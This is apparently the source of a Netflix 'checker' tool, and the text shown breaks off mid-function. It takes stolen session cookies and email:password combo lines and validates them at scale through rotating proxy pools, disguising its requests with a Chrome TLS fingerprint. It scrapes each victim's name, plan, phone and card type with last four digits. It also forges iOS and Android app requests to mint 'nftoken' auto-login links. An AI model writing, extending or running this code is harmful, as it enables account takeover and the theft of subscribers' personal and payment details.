"""checker.py — UI-independent Netflix checker (v8.2)."""

import io
import json
import os
import re
import sqlite3
import threading
import time
import zipfile
from collections import defaultdict
from dataclasses import dataclass, field
from datetime import datetime
from typing import Optional

try:
    from curl_cffi import requests as cffi_requests
    HAS_CURL = True
except ImportError:
    cffi_requests = None
    HAS_CURL = False

import requests
from requests.adapters import HTTPAdapter
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============================================================
# ==================== CONFIG ================================
# ============================================================

NETFLIX_URL = "https://www.netflix.com/account/membership"
NFT_URL_IOS = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFT_URL_ANDROID = "https://android13.prod.ftl.netflix.com/graphql"
TV_ACTIVATION_URLS = [
    "https://www.netflix.com/account/tv/activate",
    "https://www.netflix.com/tv8",
]
PROXY_TEST_URLS = [
    ("https://www.netflix.com/robots.txt", None),
    ("https://api.ipify.org?format=json", None),
    ("http://httpbin.org/ip", None),
]
CONNECT_TIMEOUT = 10
READ_TIMEOUT = 20
PROXY_TIMEOUT = 10
PROXY_COOLDOWN = 300
DEFAULT_RETRIES = 3
PROXY_TEST_PARALLEL = 60
MAX_THREADS = 100

BROWSER_HEADERS = {
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/124.0.0.0 Safari/537.36"
    ),
    "Accept": (
        "text/html,application/xhtml+xml,application/xml;q=0.9,"
        "image/avif,image/webp,*/*;q=0.8"
    ),
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Cache-Control": "max-age=0",
    "Connection": "keep-alive",
}

QUALITY_MAP = {
    "UHD": "4K+HDR",
    "ULTRA_HD": "4K+HDR",
    "HD": "1080p",
    "HIGH": "1080p",
    "MEDIUM": "720p",
    "SD": "480p",
    "LOW": "480p",
}

PLAN_MAP = {
    "standard with ads": {"name": "Standard with Ads", "quality": "1080p", "streams": 2},
    "standard": {"name": "Standard", "quality": "1080p", "streams": 2},
    "basic": {"name": "Basic", "quality": "480p", "streams": 1},
    "mobile": {"name": "Mobile", "quality": "480p", "streams": 1},
    "premium": {"name": "Premium", "quality": "4K+HDR", "streams": 4},
}

GQL_PLAN_ID_MAP = {
    "4000": {"name": "Mobile", "quality": "480p", "streams": 1},
    "4001": {"name": "Basic", "quality": "480p", "streams": 1},
    "4002": {"name": "Standard", "quality": "1080p", "streams": 2},
    "4003": {"name": "Premium", "quality": "4K+HDR", "streams": 4},
}

LOCALIZED_PLAN_MAP = {
    "temel": "basic",
    "basico": "basic",
    "básico": "basic",
    "basique": "basic",
    "einfach": "basic",
    "basis": "basic",
    "essenziale": "basic",
    "ベーシック": "basic",
    "基础": "basic",
    "기본": "basic",
    "базовый": "basic",
    "أساسي": "basic",
    "standart": "standard",
    "padrão": "standard",
    "estándar": "standard",
    "standard mit werbung": "standard with ads",
    "con anuncios": "standard with ads",
    "avec publicités": "standard with ads",
    "reklamlı standart": "standard with ads",
    "스탠다드": "standard",
    "スタンダード": "standard",
    "标准": "standard",
    "prémium": "premium",
    "premium plus": "premium",
}

_SESSION_KEYS = {"NetflixId", "SecureNetflixId", "nfvdid", "gsid"}

COUNTRY_NAMES = {
    "AD": "Andorra", "AE": "United Arab Emirates", "AF": "Afghanistan",
    "AG": "Antigua and Barbuda", "AI": "Anguilla", "AL": "Albania",
    "AM": "Armenia", "AO": "Angola", "AQ": "Antarctica",
    "AR": "Argentina", "AS": "American Samoa", "AT": "Austria",
    "AU": "Australia", "AW": "Aruba", "AX": "Åland Islands",
    "AZ": "Azerbaijan", "BA": "Bosnia and Herzegovina", "BB": "Barbados",
    "BD": "Bangladesh", "BE": "Belgium", "BF": "Burkina Faso",
    "BG": "Bulgaria", "BH": "Bahrain", "BI": "Burundi", "BJ": "Benin",
    "BL": "Saint Barthélemy", "BM": "Bermuda", "BN": "Brunei",
    "BO": "Bolivia", "BQ": "Caribbean Netherlands", "BR": "Brazil",
    "BS": "Bahamas", "BT": "Bhutan", "BV": "Bouvet Island",
    "BW": "Botswana", "BY": "Belarus", "BZ": "Belize", "CA": "Canada",
    "CC": "Cocos Islands", "CD": "DR Congo", "CF": "Central African Republic",
    "CG": "Congo", "CH": "Switzerland", "CI": "Côte d'Ivoire",
    "CK": "Cook Islands", "CL": "Chile", "CM": "Cameroon", "CN": "China",
    "CO": "Colombia", "CR": "Costa Rica", "CU": "Cuba", "CV": "Cabo Verde",
    "CW": "Curaçao", "CX": "Christmas Island", "CY": "Cyprus",
    "CZ": "Czechia", "DE": "Germany", "DJ": "Djibouti", "DK": "Denmark",
    "DM": "Dominica", "DO": "Dominican Republic", "DZ": "Algeria",
    "EC": "Ecuador", "EE": "Estonia", "EG": "Egypt",
    "EH": "Western Sahara", "ER": "Eritrea", "ES": "Spain",
    "ET": "Ethiopia", "FI": "Finland", "FJ": "Fiji",
    "FK": "Falkland Islands", "FM": "Micronesia", "FO": "Faroe Islands",
    "FR": "France", "GA": "Gabon", "GB": "United Kingdom",
    "GD": "Grenada", "GE": "Georgia", "GF": "French Guiana",
    "GG": "Guernsey", "GH": "Ghana", "GI": "Gibraltar",
    "GL": "Greenland", "GM": "Gambia", "GN": "Guinea",
    "GP": "Guadeloupe", "GQ": "Equatorial Guinea", "GR": "Greece",
    "GS": "South Georgia", "GT": "Guatemala", "GU": "Guam",
    "GW": "Guinea-Bissau", "GY": "Guyana", "HK": "Hong Kong",
    "HM": "Heard & McDonald Islands", "HN": "Honduras", "HR": "Croatia",
    "HT": "Haiti", "HU": "Hungary", "ID": "Indonesia", "IE": "Ireland",
    "IL": "Israel", "IM": "Isle of Man", "IN": "India",
    "IO": "British Indian Ocean Territory", "IQ": "Iraq", "IR": "Iran",
    "IS": "Iceland", "IT": "Italy", "JE": "Jersey", "JM": "Jamaica",
    "JO": "Jordan", "JP": "Japan", "KE": "Kenya", "KG": "Kyrgyzstan",
    "KH": "Cambodia", "KI": "Kiribati", "KM": "Comoros",
    "KN": "Saint Kitts and Nevis", "KP": "North Korea",
    "KR": "South Korea", "KW": "Kuwait", "KY": "Cayman Islands",
    "KZ": "Kazakhstan", "LA": "Laos", "LB": "Lebanon",
    "LC": "Saint Lucia", "LI": "Liechtenstein", "LK": "Sri Lanka",
    "LR": "Liberia", "LS": "Lesotho", "LT": "Lithuania",
    "LU": "Luxembourg", "LV": "Latvia", "LY": "Libya", "MA": "Morocco",
    "MC": "Monaco", "MD": "Moldova", "ME": "Montenegro",
    "MF": "Saint Martin", "MG": "Madagascar", "MH": "Marshall Islands",
    "MK": "North Macedonia", "ML": "Mali", "MM": "Myanmar",
    "MN": "Mongolia", "MO": "Macao", "MP": "Northern Mariana Islands",
    "MQ": "Martinique", "MR": "Mauritania", "MS": "Montserrat",
    "MT": "Malta", "MU": "Mauritius", "MV": "Maldives", "MW": "Malawi",
    "MX": "Mexico", "MY": "Malaysia", "MZ": "Mozambique",
    "NA": "Namibia", "NC": "New Caledonia", "NE": "Niger",
    "NF": "Norfolk Island", "NG": "Nigeria", "NI": "Nicaragua",
    "NL": "Netherlands", "NO": "Norway", "NP": "Nepal", "NR": "Nauru",
    "NU": "Niue", "NZ": "New Zealand", "OM": "Oman", "PA": "Panama",
    "PE": "Peru", "PF": "French Polynesia", "PG": "Papua New Guinea",
    "PH": "Philippines", "PK": "Pakistan", "PL": "Poland",
    "PM": "Saint Pierre and Miquelon", "PN": "Pitcairn Islands",
    "PR": "Puerto Rico", "PS": "Palestine", "PT": "Portugal",
    "PW": "Palau", "PY": "Paraguay", "QA": "Qatar", "RE": "Réunion",
    "RO": "Romania", "RS": "Serbia", "RU": "Russia", "RW": "Rwanda",
    "SA": "Saudi Arabia", "SB": "Solomon Islands", "SC": "Seychelles",
    "SD": "Sudan", "SE": "Sweden", "SG": "Singapore",
    "SH": "Saint Helena", "SI": "Slovenia",
    "SJ": "Svalbard and Jan Mayen", "SK": "Slovakia",
    "SL": "Sierra Leone", "SM": "San Marino", "SN": "Senegal",
    "SO": "Somalia", "SR": "Suriname", "SS": "South Sudan",
    "ST": "São Tomé and Príncipe", "SV": "El Salvador",
    "SX": "Sint Maarten", "SY": "Syria", "SZ": "Eswatini",
    "TC": "Turks and Caicos Islands", "TD": "Chad",
    "TF": "French Southern Territories", "TG": "Togo",
    "TH": "Thailand", "TJ": "Tajikistan", "TK": "Tokelau",
    "TL": "Timor-Leste", "TM": "Turkmenistan", "TN": "Tunisia",
    "TO": "Tonga", "TR": "Turkey", "TT": "Trinidad and Tobago",
    "TV": "Tuvalu", "TW": "Taiwan", "TZ": "Tanzania",
    "UA": "Ukraine", "UG": "Uganda",
    "UM": "U.S. Minor Outlying Islands", "US": "United States",
    "UY": "Uruguay", "UZ": "Uzbekistan", "VA": "Vatican City",
    "VC": "Saint Vincent and the Grenadines", "VE": "Venezuela",
    "VG": "British Virgin Islands", "VI": "U.S. Virgin Islands",
    "VN": "Vietnam", "VU": "Vanuatu", "WF": "Wallis and Futuna",
    "WS": "Samoa", "YE": "Yemen", "YT": "Mayotte",
    "ZA": "South Africa", "ZM": "Zambia", "ZW": "Zimbabwe",
}


# ============================================================
# ==================== DATACLASS =============================
# ============================================================

@dataclass
class CheckResult:
    status: str = "ERROR"
    msg: str = ""
    email: str = "N/A"
    owner_name: str = "N/A"
    plan: str = "UNKNOWN"
    tier: str = "OTHER"
    country_code: str = "XX"
    country_name: str = "Unknown"
    next_billing: str = "N/A"
    phone: str = "N/A"
    price: str = "N/A"
    card_display: str = "N/A"
    profiles: int = 0
    profile_names: str = "N/A"
    profile_name: str = "N/A"
    member_since: str = "N/A"
    video_quality: str = "N/A"
    screens: str = "N/A"
    member_status: str = "N/A"
    login_url: str = "N/A"
    mobile_login_url: str = "N/A"
    nftoken: str = "N/A"
    cookie: str = ""
    proxy_used: str = ""
    attempts: int = 1
    extra_members: int = 0
    verified: str = "false"
    issues: list = field(default_factory=list)


# ============================================================
# ==================== PARSING ENGINE ========================
# ============================================================

def _decode_js_hex(s: str) -> str:
    return re.sub(
        r"\\x([0-9a-fA-F]{2})",
        lambda m: chr(int(m.group(1), 16)),
        s,
    )


def _clean_price(s: str) -> str:
    if not s:
        return s
    if "\\u" in s or "\\U" in s:
        try:
            s = s.encode("ascii").decode("unicode_escape")
        except Exception:
            pass
    return s.replace("\u00a0", " ").replace("\xa0", " ").strip()


def _parse_date(val) -> str:
    if not val:
        return ""
    s = str(val).strip().rstrip("Z")
    try:
        s = s.encode("raw_unicode_escape").decode("unicode_escape")
    except Exception:
        pass
    s = (
        s.replace("\\x20", " ")
        .replace("\\u0020", " ")
        .replace("&nbsp;", " ")
        .strip()
    )
    if re.search(r"[A-Za-z]", s) and re.search(r"\d", s):
        m = re.match(r"^(\d{4})-(\d{2})-(\d{2})", s)
        if m:
            try:
                return datetime(
                    int(m.group(1)), int(m.group(2)), int(m.group(3))
                ).strftime("%B %d, %Y")
            except Exception:
                pass
        return s
    if re.match(r"^\d+$", s):
        ts = int(s)
        try:
            if ts > 9_999_999_999:
                ts = ts / 1000
            return datetime.utcfromtimestamp(ts).strftime("%B %d, %Y")
        except Exception:
            pass
    m = re.match(r"^(\d{4})-(\d{2})-(\d{2})", s)
    if m:
        try:
            return datetime(
                int(m.group(1)), int(m.group(2)), int(m.group(3))
            ).strftime("%B %d, %Y")
        except Exception:
            pass
    return s


def _brace_extract(html_text: str, start_pos: int):
    raw = _decode_js_hex(html_text[start_pos:start_pos + 100000])
    depth = 0
    in_str = False
    esc = False
    for i, c in enumerate(raw):
        if esc:
            esc = False
        elif c == "\\" and in_str:
            esc = True
        elif c == '"':
            in_str = not in_str
        elif not in_str:
            if c in "{[":
                depth += 1
            elif c in "]}":
                depth -= 1
                if depth == 0:
                    try:
                        return json.loads(raw[:i + 1])
                    except Exception:
                        return None
    return None


def _falcon_val(field_obj):
    return field_obj.get("value") if isinstance(field_obj, dict) else field_obj


def _extract_userinfo(html_text: str) -> dict:
    m = re.search(r'"userInfo"\s*:\s*\{[^{]*"data"\s*:\s*(\{)', html_text)
    if not m:
        return {}
    result = _brace_extract(html_text, m.start(1))
    return result if isinstance(result, dict) else {}


def _extract_member_plan(html_text: str) -> dict:
    result = {}
    m = re.search(
        r'"currentPlan"\s*:\s*\{[^{]*"fieldGroup"\s*:\s*"MemberPlan"\s*,\s*"fields"\s*:\s*(\{)',
        html_text,
    )
    if not m:
        m = re.search(
            r'"fieldGroup"\s*:\s*"MemberPlan"\s*,\s*"fields"\s*:\s*(\{)',
            html_text,
        )
    if not m:
        return result
    fields = _brace_extract(html_text, m.start(1))
    if not isinstance(fields, dict):
        return result
    fv = _falcon_val
    plan_name = fv(fields.get("localizedPlanName")) or fv(fields.get("planName"))
    raw_quality = fv(fields.get("videoQuality"))
    max_streams = fv(fields.get("maxStreams"))
    has_ads = fv(fields.get("hasAds"))
    next_billing_raw = fv(fields.get("nextBillingDate"))
    price_raw = fv(fields.get("planPrice")) or fv(fields.get("formattedPlanPrice"))
    is_on_hold = fv(fields.get("isOnHold"))
    num_extra = fv(fields.get("numExtraMembers"))

    if plan_name:
        result["plan_name"] = str(plan_name)
    if raw_quality:
        result["quality"] = QUALITY_MAP.get(
            str(raw_quality).upper(), str(raw_quality)
        )
    if max_streams is not None:
        result["max_streams"] = str(max_streams)
    if has_ads is not None:
        result["has_ads"] = bool(has_ads)
    if next_billing_raw:
        result["next_billing"] = _parse_date(str(next_billing_raw))
    if price_raw:
        result["price"] = _clean_price(str(price_raw))
    if is_on_hold is not None:
        result["is_on_hold"] = bool(is_on_hold)
    if num_extra is not None:
        result["num_extra_members"] = (
            int(num_extra) if str(num_extra).isdigit() else 0
        )
    return result


def _extract_growth_hold(html_text: str) -> dict:
    result = {}
    m = re.search(r'"isUserOnHold"\s*:\s*(true|false)', html_text, re.IGNORECASE)
    if m:
        result["is_on_hold"] = m.group(1).lower() == "true"
    m = re.search(r'"serviceEndReason"\s*:\s*"([^"]+)"', html_text)
    if m:
        result["service_end_reason"] = m.group(1)
    return result


def _extract_growth_account(html_text: str) -> dict:
    result = {}
    m = re.search(
        r'"currentPlan"\s*:\s*\{"__typename"\s*:\s*"GrowthCustomerPlanPackage".*?'
        r'"attributes"\s*:\s*\{"__typename"\s*:\s*"GrowthPlanAttributes"[^}]*\}\s*,\s*"name"\s*:\s*"([^"]+)"',
        html_text,
    )
    if m:
        result["plan_name"] = m.group(1)
    m = re.search(
        r'"currentPlan"\s*:\s*\{"__typename"\s*:\s*"GrowthCustomerPlanPackage"\s*,\s*"plan"\s*:\s*\{[^}]*?"planId"\s*:\s*"(\d+)"',
        html_text,
    )
    if m:
        result["plan_id"] = m.group(1)

    canonical = None
    if result.get("plan_id") and result["plan_id"] in GQL_PLAN_ID_MAP:
        canonical = GQL_PLAN_ID_MAP[result["plan_id"]]
    elif result.get("plan_name"):
        pname = result["plan_name"].lower()
        if pname in LOCALIZED_PLAN_MAP:
            key = LOCALIZED_PLAN_MAP[pname]
            for pk, info in PLAN_MAP.items():
                if pk == key or info["name"].lower() == key:
                    canonical = info
                    break
        else:
            for key, info in PLAN_MAP.items():
                if key in pname:
                    canonical = info
                    break
    if canonical:
        result["canonical_plan"] = canonical

    html_decoded = _decode_js_hex(html_text)
    m = re.search(
        r'"nextBillingDate"\s*:\s*\{"__typename"\s*:\s*"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"]+)"',
        html_decoded,
    )
    if m:
        result["next_billing"] = _parse_date(m.group(1))
    m = re.search(r'"memberSince"\s*:\s*"(\d{4}-\d{2}-\d{2})', html_decoded)
    if m:
        result["member_since"] = _parse_date(m.group(1))
    return result


def _extract_payment_info(html_text: str) -> dict:
    result = {}
    html_decoded = _decode_js_hex(html_text)
    m = re.search(
        r'"paymentMethods"\s*:\s*\{"fieldType"\s*:\s*"Custom"\s*,\s*"value"\s*:\s*(\[)',
        html_decoded,
    )
    if not m:
        m = re.search(
            r'"paymentMethods"\s*:\s*\{[^[]*"value"\s*:\s*(\[)',
            html_decoded,
        )
    if not m:
        return result
    arr = _brace_extract(html_decoded, m.start(1))
    if not isinstance(arr, list) or not arr:
        return result
    first = arr[0]
    if isinstance(first, dict) and "value" in first:
        pm = first["value"]
        if not isinstance(pm, dict):
            return result

        def fv(key):
            f = pm.get(key, {})
            return f.get("value") if isinstance(f, dict) else f

        partner = fv("partnerDisplayName")
        is_third = fv("thirdPartyBillingPartner")
        card_type = fv("creditCardType") or fv("paymentType")
        last_four = fv("cardLastFour") or fv("lastFourDigits") or fv("lastFour")
        alt_method = fv("paymentMethod")
        display_text = fv("displayText")

        result["is_third_party"] = bool(is_third)
        result["partner_name"] = str(partner) if partner else ""
        parts = []
        if partner and is_third:
            parts.append(str(partner))
            result["card_type"] = str(partner)
        elif card_type:
            ct = str(card_type)
            result["card_type"] = ct.upper() if len(ct) <= 10 else ct.title()
            parts.append(result["card_type"])
            if last_four:
                result["card_last4"] = str(last_four)
                parts.append(f"···· {last_four}")
        elif alt_method:
            method_str = str(alt_method).upper()
            result["card_type"] = method_str
            parts.append(method_str)
        result["payment"] = " ".join(parts) if parts else ""
    return result


def _extract_profiles_list(html_text: str):
    html_decoded = _decode_js_hex(html_text)
    names = []
    seen = set()
    for m in re.finditer(r'"profileName"\s*:\s*"([^"]{1,60})"', html_decoded):
        name = m.group(1).strip()
        if name and name not in seen:
            seen.add(name)
            names.append(name)
    total_count = len(names)
    m = re.search(r'"profiles"\s*:\s*(\[)', html_decoded)
    if m:
        arr = _brace_extract(html_decoded, m.start(1))
        if isinstance(arr, list) and len(arr) > total_count:
            total_count = len(arr)
    return names, total_count


# ============================================================
# ==================== COOKIE PARSING ========================
# ============================================================

def parse_combo_line(line: str):
    line = line.strip()
    if not line or "|" not in line or "NetflixId" not in line:
        return None
    parts = [p.strip() for p in line.split("|")]
    result = {"cookies": {}}
    first = parts[0]
    if ":" in first:
        email, _, password = first.partition(":")
        result["email"] = email.strip()
        if password.strip():
            result["password"] = password.strip()
    for part in parts[1:]:
        if "=" not in part:
            continue
        key, _, value = part.partition("=")
        key = key.strip()
        value = value.strip()
        if key in ("NetflixId", "SecureNetflixId", "nfvdid"):
            result["cookies"][key] = value
    return result if result["cookies"].get("NetflixId") else None


def parse_json_cookies(text: str) -> dict:
    cookies = {}
    try:
        data = json.loads(text)
        if isinstance(data, list):
            for item in data:
                if isinstance(item, dict) and "name" in item and "value" in item:
                    cookies[item["name"]] = item["value"]
        elif isinstance(data, dict):
            inner = data.get("cookies")
            if isinstance(inner, list):
                for item in inner:
                    if isinstance(item, dict) and "name" in item and "value" in item:
                        cookies[item["name"]] = item["value"]
            elif isinstance(inner, dict):
                cookies.update(inner)
            if not cookies and isinstance(data.get("cookie"), str):
                cookies = parse_header_cookies(data["cookie"])
            if not cookies:
                cookies = data
    except Exception:
        pass
    return cookies


def parse_netscape_cookies(text: str) -> dict:
    cookies = {}
    for raw_line in text.splitlines():
        parts = raw_line.strip().split("\t")
        if len(parts) >= 7:
            cookies[parts[5].strip()] = parts[6].strip()
    return cookies


def parse_header_cookies(text: str) -> dict:
    cookies = {}
    for part in text.split(";"):
        if "=" in part:
            name, _, value = part.partition("=")
            name = name.strip()
            if name and len(name) < 80 and "\n" not in name:
                cookies[name] = value.strip()
    return cookies


def auto_parse_cookies(text: str) -> dict:
    text = (text or "").strip()
    if not text:
        return {}
    if text.startswith("[") or text.startswith("{"):
        res = parse_json_cookies(text)
        if res:
            return res
    res = parse_netscape_cookies(text)
    if res:
        return res
    for line in text.splitlines():
        parsed = parse_combo_line(line)
        if parsed and parsed.get("cookies"):
            return parsed["cookies"]
    if "\n" in text:
        nl_cookies = {}
        for line in text.splitlines():
            line = line.strip()
            if "=" in line and "\t" not in line:
                name, _, value = line.partition("=")
                if name.strip() and len(name.strip()) < 80:
                    nl_cookies[name.strip()] = value.strip()
        if nl_cookies and any(k in nl_cookies for k in _SESSION_KEYS):
            return nl_cookies
    res = parse_header_cookies(text)
    if res:
        return res
    m = re.search(r'NetflixId["\s:=]+([^\s;"\',]{15,})', text)
    if m:
        return {"NetflixId": m.group(1)}
    return {}


def format_clean_cookie(cookie_text: str) -> str:
    c = auto_parse_cookies(cookie_text)
    if not c:
        return cookie_text.strip()
    priority = ["NetflixId", "SecureNetflixId", "nfvdid", "gsid"]
    ordered = []
    for k in priority:
        if k in c:
            ordered.append(f"{k}={c[k]}")
    for k, v in c.items():
        if k not in priority:
            ordered.append(f"{k}={v}")
    return "; ".join(ordered)


def format_netscape_cookie(cookie_text: str) -> str:
    c = auto_parse_cookies(cookie_text)
    if not c:
        return cookie_text.strip()
    exp = "9999999999"
    lines = ["# Netscape HTTP Cookie File"]
    for k, v in c.items():
        if k in _SESSION_KEYS or k in (
            "NetflixId",
            "SecureNetflixId",
            "nfvdid",
            "gsid",
        ):
            lines.append(f".netflix.com\tTRUE\t/\tTRUE\t{exp}\t{k}\t{v}")
    return "\n".join(lines)


def split_json_cookies(text: str) -> list:
    try:
        data = json.loads(text)
    except Exception:
        return [text]
    if not isinstance(data, list) or not data:
        return [text]
    if all(isinstance(x, dict) and "name" in x and "value" in x for x in data):
        return [text]
    if all(isinstance(x, dict) for x in data):
        out = []
        for obj in data:
            parts = [f"{k}={v}" for k, v in obj.items() if v]
            if parts and any("NetflixId" in p or "nfvdid" in p for p in parts):
                out.append("; ".join(parts))
        if out:
            return out
    if all(isinstance(x, list) for x in data):
        out = []
        for sub in data:
            if all(
                isinstance(i, dict) and "name" in i and "value" in i
                for i in sub
            ):
                parts = [f"{i['name']}={i['value']}" for i in sub]
                if any("NetflixId" in p or "nfvdid" in p for p in parts):
                    out.append("; ".join(parts))
        if out:
            return out
    return [text]


def _block_to_cookie_string(block: str) -> str:
    c = auto_parse_cookies(block)
    if not c:
        return ""
    if not any(k in c for k in _SESSION_KEYS):
        return ""
    return format_clean_cookie(block)


def split_cookies_from_text(text: str) -> list:
    text = (text or "").strip()
    if not text:
        return []

    if text.startswith(("[", "{")):
        j = split_json_cookies(text)
        if j and (len(j) > 1 or j[0] != text):
            return [x for x in j if x]

    if "\t" in text and parse_netscape_cookies(text):
        return [text]

    combos = [
        ln.strip()
        for ln in text.splitlines()
        if "|" in ln and "NetflixId" in ln
    ]
    if len(combos) > 1:
        return combos

    if "\n\n" in text:
        blocks = [
            b.strip() for b in re.split(r"\n\s*\n+", text) if b.strip()
        ]
        if len(blocks) > 1:
            out = []
            any_cookie = False
            for b in blocks:
                cb = _block_to_cookie_string(b)
                if cb:
                    any_cookie = True
                    out.append(cb)
                else:
                    out.append(b)
            if any_cookie:
                return out

    lines = [l.strip() for l in text.splitlines() if l.strip()]
    if len(lines) > 1:
        ck = [l for l in lines if "NetflixId" in l or "nfvdid" in l]
        if len(ck) > 1:
            return ck

    cb = _block_to_cookie_string(text)
    return [cb if cb else text]


# ============================================================
# ==================== PROXY POOL ============================
# ============================================================

def parse_proxy(p: str):
    p = (p or "").strip()
    if not p:
        return None
    if any(ch.isspace() for ch in p):
        return None
    if "://" in p:
        scheme, rest = p.split("://", 1)
        scheme = scheme.lower()
        if scheme == "socks5":
            p = f"socks5h://{rest}"
        elif scheme == "socks4":
            p = f"socks4a://{rest}"
        return {"http": p, "https": p}
    if "@" in p:
        u = f"http://{p}"
        return {"http": u, "https": u}
    parts = p.split(":")
    if len(parts) == 2 and parts[1].isdigit():
        u = f"http://{parts[0]}:{parts[1]}"
        return {"http": u, "https": u}
    if len(parts) == 4:
        host, port, user, password = parts
        u = f"http://{user}:{password}@{host}:{port}"
        return {"http": u, "https": u}
    return None


def parse_proxies_from_text(text: str) -> list:
    out, seen = [], set()
    for token in re.split(r"[\s,]+", (text or "").strip()):
        p = token.strip()
        if p and p not in seen and parse_proxy(p):
            seen.add(p)
            out.append(p)
    return out


def is_proxy_list_text(text: str) -> bool:
    text = (text or "").strip()
    if not text:
        return False
    low = text.lower()
    if "netflixid" in low or "nfvdid" in low:
        return False
    tokens = [t for t in re.split(r"[\s,]+", text) if t]
    if not tokens:
        return False
    good = sum(1 for t in tokens if parse_proxy(t))
    return good >= 1 and good >= int(len(tokens) * 0.6)


def check_proxy(proxy_str: str):
    proxy = parse_proxy(proxy_str)
    if not proxy:
        return False, "invalid_format", 0.0
    for url, _ in PROXY_TEST_URLS:
        try:
            t0 = time.time()
            sess = requests.Session()
            sess.trust_env = False
            r = sess.get(
                url, proxies=proxy, timeout=PROXY_TIMEOUT, verify=False
            )
            elapsed = (time.time() - t0) * 1000
            sess.close()
            if r.status_code in (200, 204):
                return True, "OK", elapsed
        except Exception:
            continue
    return False, "dead", 0.0


class ProxyPool:
    def __init__(self):
        self._proxies = []
        self._cooldowns = {}
        self._lock = threading.Lock()
        self.killed_count = 0
        self.initial_total = 0

    def set_working(self, working_list):
        with self._lock:
            self._proxies = [
                {"url": p, "latency": l} for p, l in working_list
            ]
            self._proxies.sort(key=lambda x: x["latency"])
            self.initial_total = len(self._proxies)
            self._cooldowns.clear()
            self.killed_count = 0

    def add_working(self, working_list):
        with self._lock:
            existing = {p["url"]: p for p in self._proxies}
            for p, l in working_list:
                existing[p] = {"url": p, "latency": l}
            self._proxies = sorted(
                existing.values(), key=lambda x: x["latency"]
            )
            self.initial_total = len(self._proxies)
            self._cooldowns.clear()
            self.killed_count = 0

    def get(self):
        with self._lock:
            now = time.time()
            for p in self._proxies:
                if now > self._cooldowns.get(p["url"], 0):
                    return p["url"]
            if self._proxies:
                return min(
                    self._proxies,
                    key=lambda x: self._cooldowns.get(x["url"], 0),
                )["url"]
            return None

    def kill(self, proxy_str: str):
        with self._lock:
            if proxy_str in [p["url"] for p in self._proxies]:
                self._cooldowns[proxy_str] = time.time() + PROXY_COOLDOWN
                self.killed_count += 1

    def mark_failed(self, proxy_str: str):
        with self._lock:
            if proxy_str not in [p["url"] for p in self._proxies]:
                return
            self._cooldowns[proxy_str] = time.time() + 60
            self.killed_count += 1

    def get_alive_proxies(self):
        with self._lock:
            now = time.time()
            return [
                p["url"]
                for p in self._proxies
                if now > self._cooldowns.get(p["url"], 0)
            ]

    def get_all_proxies(self):
        with self._lock:
            return [p["url"] for p in self._proxies]

    def clear(self):
        with self._lock:
            self._proxies = []
            self._cooldowns.clear()
            self.killed_count = 0
            self.initial_total = 0

    @property
    def alive_count(self):
        return len(self.get_alive_proxies())

    def __len__(self):
        return len(self.get_alive_proxies())

    @property
    def has(self):
        return len(self._proxies) > 0


# ============================================================
# ==================== SESSIONS ==============================
# ============================================================

_tls = threading.local()


def get_session():
    sess = getattr(_tls, "session", None)
    if sess is None:
        if HAS_CURL:
            sess = cffi_requests.Session(impersonate="chrome110")
        else:
            sess = requests.Session()
            sess.mount(
                "https://",
                HTTPAdapter(pool_connections=8, pool_maxsize=8, max_retries=0),
            )
            sess.mount(
                "http://",
                HTTPAdapter(pool_connections=8, pool_maxsize=8, max_retries=0),
            )
        sess.trust_env = False
        sess.headers.update(BROWSER_HEADERS)
        _tls.session = sess
    return sess


def _set_cookie_safe(session, k, v, domain=".netflix.com", path="/"):
    try:
        session.cookies.set(k, v, domain=domain, path=path)
    except Exception:
        try:
            session.cookies.set(k, v)
        except Exception:
            pass


# ============================================================
# ==================== NFT TOKEN GEN =========================
# ============================================================

def generate_nftoken_ios(cookies: dict, proxy: Optional[str] = None) -> dict:
    if not cookies.get("NetflixId"):
        return {"success": False, "error": "NetflixId missing"}
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        for k, v in cookies.items():
            _set_cookie_safe(s, k, v)
        params = {
            "appVersion": "15.48.1",
            "device_type": "NFAPPL-02-",
            "esn": "NFAPPL-02-IPHONE8%3D1-PXA-A2111-D4F5B3A6E7C8D9E0F1A2B3C4D5E6F7A8B9C0D1E2F3A4B5C6",
            "idiom": "phone",
            "iosVersion": "15.8.5",
            "pathFormat": "graph",
            "responseFormat": "json",
            "path": '["account","token","default"]',
            "config": json.dumps(
                {
                    "device_type": "NFAPPL-02-",
                    "idiom": "phone",
                    "iosVersion": "15.8.5",
                    "appVersion": "15.48.1",
                }
            ),
        }
        headers = {
            "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
            "Accept": "application/json",
            "x-netflix.client.type": "argo",
            "x-netflix.request.routing": json.dumps(
                {
                    "path": "/nq/mobile/nqios/~15.48.0/user",
                    "control_tag": "iosui_argo",
                }
            ),
            "x-netflix.context": "{}",
            "x-netflix.profiles": "{}",
            "x-netflix.app-version": "15.48.1",
            "x-netflix.idiom": "phone",
            "x-netflix.os.version": "15.8.5",
            "x-netflix.device.model": "iPhone8,1",
        }
        r = s.get(
            NFT_URL_IOS,
            params=params,
            headers=headers,
            timeout=15,
            verify=False,
            proxies=proxies,
        )
        if r.status_code == 200:
            token = (
                r.json()
                .get("value", {})
                .get("account", {})
                .get("token", {})
                .get("default", {})
                .get("token")
            )
            if token:
                return {
                    "success": True,
                    "token": token,
                    "pc_url": f"https://www.netflix.com/account?nftoken={token}",
                    "mobile_url": f"https://www.netflix.com/unsupported?nftoken={token}",
                }
    except Exception:
        pass
    return {"success": False, "error": "iOS endpoint failed"}


def generate_nftoken_android(
    cookies: dict, proxy: Optional[str] = None
) -> dict:
    if not cookies.get("NetflixId"):
        return {"success": False, "error": "NetflixId missing"}
    proxies = parse_proxy(proxy) if proxy else None
    try:
        s = requests.Session()
        s.trust_env = False
        for k, v in cookies.items():
            _set_cookie_safe(s, k, v)
        payload = {
            "operationName": "CreateAutoLoginToken",
